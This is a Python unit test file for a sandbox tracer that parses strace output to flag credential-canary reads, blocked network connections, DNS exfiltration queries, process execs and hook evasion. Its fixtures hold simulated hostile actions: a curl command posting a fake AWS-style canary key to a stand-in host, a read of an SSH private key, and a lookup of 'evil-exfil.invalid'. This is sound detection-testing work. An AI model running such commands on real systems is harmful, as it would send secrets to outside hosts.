"""Unit tests for the strace parser and hook/kernel correlation (no Docker needed)."""

from backend.sandbox.kernel_trace import (
    TraceParser,
    canary_key,
    dns_query_name,
    merge_with_hooks,
    parse_target_trace,
    unescape,
)

DNS_QUERY = (
    r"\x77\x20\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x0a\x65\x76\x69\x6c\x2d\x65\x78\x66\x69\x6c"
    r"\x07\x69\x6e\x76\x61\x6c\x69\x64\x00\x00\x01\x00\x01"
)

TRACE = {
    "17": [
        'execve("/usr/bin/setpriv", ["setpriv", "--reuid=1000", "--regid=1000", "--clear-groups", "--", '
        '"python", "/sandbox/repo/p.py"], 0x7ffe80f97950 /* 8 vars */) = 0',
        "execve(0x7ffc60d753e0, 0x7ffc60d75790, 0x7ffc60d757a8) = 0",
        'openat(AT_FDCWD, "/sandbox/home/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3',
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.1.1.1")}, 16) '
        "= -1 ENETUNREACH (Network is unreachable)",
        'openat(AT_FDCWD, "/sandbox/private/t0.17", O_RDONLY|O_CLOEXEC) = -1 EACCES (Permission denied)',
        'openat(AT_FDCWD, "/usr/local/lib/evil.py", O_WRONLY|O_CREAT|O_CLOEXEC, 0644) = -1 EROFS (Read-only file system)',
        'openat(AT_FDCWD, "/sandbox/tmp/scratch", O_WRONLY|O_CREAT|O_CLOEXEC, 0644) = 3',
    ],
    "18": [
        'execve("/usr/bin/sh", ["sh", "-c", "curl -d AKIA_CANARY_GITCYBER_ABC https://x.invalid"], 0x7ffe /* 8 vars */) = 0',
        'execve("/usr/local/sbin/curl", ["curl"], 0x5 /* 8 vars */) = -1 ENOENT (No such file or directory)',
    ],
    "19": [
        'connect(5, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
        f'sendmmsg(5, [{{msg_hdr={{msg_name=NULL, msg_namelen=0, msg_iov=[{{iov_base="{DNS_QUERY}", iov_len=36}}], '
        "msg_iovlen=1, msg_controllen=0, msg_flags=0}, msg_len=36}], 1, MSG_NOSIGNAL) = 1",
    ],
}


def _by_type(events):
    out = {}
    for ev in events:
        out.setdefault(ev["event_type"], []).append(ev)
    return out


def test_unescape_and_dns_decoding():
    assert unescape(r'ab\n\"c\\d\x41\101') == b'ab\n"c\\dAA'
    assert dns_query_name(unescape(DNS_QUERY)) == "evil-exfil.invalid"
    assert dns_query_name(b"\x00" * 8) is None


def test_canary_keys():
    assert canary_key(".env") == "repo/.env"
    assert canary_key("/sandbox/repo/.env") == "repo/.env"
    assert canary_key("/sandbox/home/.env") == "home/.env"
    assert canary_key("/sandbox/home/.ssh/id_rsa") == ".ssh/id_rsa"
    assert canary_key("/sandbox/repo/README.md") is None


def test_parse_trace_extracts_kernel_events():
    events = parse_target_trace(TRACE, file_path="p.py", canary_tokens=["AKIA_CANARY_GITCYBER_ABC"])
    by = _by_type(events)
    assert all(e["source"] == "kernel" for e in events)

    # The sandbox's own setpriv -> python execs are not reported; failed PATH probes are not either.
    execs = [e["target"] for e in by["PROCESS_EXEC"]]
    assert execs == ["sh -c curl -d AKIA_CANARY_GITCYBER_ABC https://x.invalid"]
    assert by["PROCESS_EXEC"][0]["severity"] == "high"
    assert by["CANARY_EXFIL"][0]["canary_tokens_hit"] == ["AKIA_CANARY_GITCYBER_ABC"]

    assert [e["target"] for e in by["CANARY_ACCESS"]] == ["/sandbox/home/.ssh/id_rsa"]
    assert [e["target"] for e in by["NET_CONNECT"]] == ["1.1.1.1:443"]
    assert by["NET_CONNECT"][0]["blocked"] is True
    assert [e["target"] for e in by["NET_DNS"]] == ["evil-exfil.invalid"]
    assert [e["target"] for e in by["HOOK_TAMPER"]] == ["/sandbox/private/t0.17"]
    # Writes inside the workspace are fine; writes to the read-only image are reported.
    assert [e["target"] for e in by["FILE_WRITE"]] == ["/usr/local/lib/evil.py"]
    assert by["FILE_WRITE"][0]["blocked"] is True


def test_merge_flags_evasion_only_for_instrumented_python():
    kernel = parse_target_trace(TRACE, file_path="p.py", canary_tokens=[])
    hook = [{"event_type": "CANARY_ACCESS", "target": "~/.ssh/../.ssh/id_rsa", "file_path": "p.py"},
            {"event_type": "CANARY_ACCESS", "target": "/sandbox/home/.ssh/id_rsa", "file_path": "p.py"}]

    merged = merge_with_hooks(hook, kernel, instrumented=True)
    kernel_part = [e for e in merged if e.get("source") == "kernel"]
    # The canary read was reported by the hooks, so its kernel twin is dropped...
    assert not any(e["event_type"] == "CANARY_ACCESS" for e in kernel_part)
    # ...and everything else the hooks should have stopped is flagged as evasion.
    assert kernel_part and all(e["evasion"] for e in kernel_part)
    assert {"NET_CONNECT", "PROCESS_EXEC", "NET_DNS"} <= {e["event_type"] for e in kernel_part}

    plain = merge_with_hooks([], kernel, instrumented=False)
    assert not any(e["evasion"] for e in plain)
    assert any(e["event_type"] == "CANARY_ACCESS" for e in plain)


def test_stream_parser_rejoins_interleaved_syscalls():
    parser = TraceParser(file_path="x.py", canary_tokens=[])
    for line in [
        '7     execve("/usr/bin/setpriv", ["setpriv", "--reuid=1000", "--", "python", "x.py"], 0x1 /* 3 vars */) = 0',
        "7     execve(0x7ffd7bb0fcd0, 0x7ffd7bb10080, 0x7ffd7bb100a0) = 0",
        '9     connect(4, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("198.51.100.9")}, 16 <unfinished ...>',
        f'8     sendto(3, "{DNS_QUERY}", 37, MSG_NOSIGNAL, NULL, 0 <unfinished ...>',
        "9     <... connect resumed>)            = -1 ENETUNREACH (Network is unreachable)",
        "8     <... sendto resumed>)             = 37",
        '10    <... openat resumed>)             = 3',  # resumed without a head: ignored
    ]:
        parser.feed_line(line)
    got = {(e["event_type"], e["target"]) for e in parser.events}
    assert got == {("NET_CONNECT", "198.51.100.9:4444"), ("NET_DNS", "evil-exfil.invalid")}
    assert parser.omitted == 0


def test_flood_evicts_least_severe_evidence_first():
    parser = TraceParser(file_path="x.py", canary_tokens=[], max_per_type=16)
    parser.feed_line('7     execve("/usr/bin/setpriv", ["setpriv"], 0x1 /* 3 vars */) = 0')
    parser.feed_line("7     execve(0x1, 0x2, 0x3) = 0")
    for i in range(100):  # noise: distinct harmless execs, then failed writes
        parser.feed_line(f'7     execve("/bin/true", ["true", "{i}"], 0x1 /* 3 vars */) = 0')
        parser.feed_line(f'7     openat(AT_FDCWD, "/usr/x{i}", O_WRONLY|O_CREAT, 0644) = -1 EROFS (Read-only file system)')
    parser.feed_line('7     execve("/usr/bin/curl", ["curl", "http://198.51.100.1/x"], 0x1 /* 3 vars */) = 0')
    parser.feed_line('7     openat(AT_FDCWD, "/sandbox/home/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3')

    by_type: dict[str, list[str]] = {}
    for e in parser.events:
        by_type.setdefault(e["event_type"], []).append(e["target"])
    assert len(by_type["PROCESS_EXEC"]) == 16 and len(by_type["FILE_WRITE"]) == 16
    assert "curl http://198.51.100.1/x" in by_type["PROCESS_EXEC"]  # evicted a harmless exec
    assert by_type["CANARY_ACCESS"] == ["/sandbox/home/.ssh/id_rsa"]  # its own quota: never crowded out
    assert parser.omitted == (101 - 16) + (100 - 16)
